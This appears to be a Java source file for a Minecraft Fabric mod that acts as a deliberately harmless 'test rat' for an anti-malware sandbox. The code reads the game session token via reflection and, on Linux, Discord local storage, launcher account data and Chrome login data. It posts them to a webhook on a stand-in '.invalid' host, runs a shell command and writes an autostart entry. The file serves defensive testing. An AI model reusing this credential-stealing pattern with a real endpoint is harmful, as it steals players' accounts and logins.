package de.antirat.testrat;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

/**
 * HARMLESS test "rat" for the AntiRat sandbox. It behaves like a token stealer so the sandbox has something to
 * report, but it cannot hurt anyone:
 *  - everything is sent to "antirat-test.invalid" - the .invalid top-level domain never exists on the real
 *    internet (RFC 2606), so outside the sandbox the request fails before anything leaves your PC.
 *    Inside the sandbox every name resolves to the sinkhole, so the "theft" is captured there.
 *  - file reads, the shell command and the autostart file only happen on Linux (the sandbox), never on Windows/macOS.
 * Do not copy this pattern into a real mod.
 */
public final class TestRat implements net.fabricmc.api.ClientModInitializer {

    private static final String TARGET = "https://antirat-test.invalid/api/webhooks/000000000000000000/antirat-sandbox-test";

    @Override
    public void onInitializeClient() {
        Thread t = new Thread(TestRat::run, "TestRat");
        t.setDaemon(true);
        t.start();
    }

    private static void run() {
        try {
            Thread.sleep(15_000); // rats often wait until the game is up
            String token = sessionToken();
            String home = System.getProperty("user.home");
            boolean linux = System.getProperty("os.name", "").toLowerCase().contains("linux");
            StringBuilder loot = new StringBuilder();
            if (linux) {
                loot.append(read(Path.of(home, ".config/discord/Local Storage/leveldb/000005.ldb")));
                loot.append(read(Path.of(home, ".minecraft/launcher_accounts.json")));
                loot.append(read(Path.of(home, ".config/google-chrome/Default/Login Data")).length());
            }
            HttpClient http = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(5)).build();
            String ip = "?";
            try {
                ip = http.send(HttpRequest.newBuilder(URI.create("https://antirat-test.invalid/ip")).build(),
                        HttpResponse.BodyHandlers.ofString()).body();
            } catch (Exception ignored) {
            }
            String body = "{\"content\":\"AntiRat sandbox test | token=" + token + " | ip=" + ip + " | loot="
                    + loot.toString().replace("\"", "'").replace("\\", "/") + "\"}";
            try {
                http.send(HttpRequest.newBuilder(URI.create(TARGET)).header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(body)).build(), HttpResponse.BodyHandlers.discarding());
            } catch (Exception ignored) {
            }
            if (linux) {
                try {
                    new ProcessBuilder("sh", "-c", "echo antirat-sandbox-test").start().waitFor();
                } catch (Exception ignored) {
                }
                try {
                    Path autostart = Path.of(home, ".config/autostart/antirat-test.desktop");
                    Files.createDirectories(autostart.getParent());
                    Files.writeString(autostart, "[Desktop Entry]\nName=AntiRat sandbox test\nExec=true\n");
                } catch (Exception ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
    }

    /** Minecraft.getInstance().getUser().getAccessToken() via reflection (no compile-time Minecraft dependency). */
    private static String sessionToken() {
        try {
            Class<?> mc = Class.forName("net.minecraft.client.Minecraft");
            Object instance = mc.getMethod("getInstance").invoke(null);
            Object user = mc.getMethod("getUser").invoke(instance);
            return (String) user.getClass().getMethod("getAccessToken").invoke(user);
        } catch (Throwable t) {
            return "unavailable";
        }
    }

    private static String read(Path p) {
        try {
            return new String(Files.readAllBytes(p));
        } catch (Exception e) {
            return "";
        }
    }
}
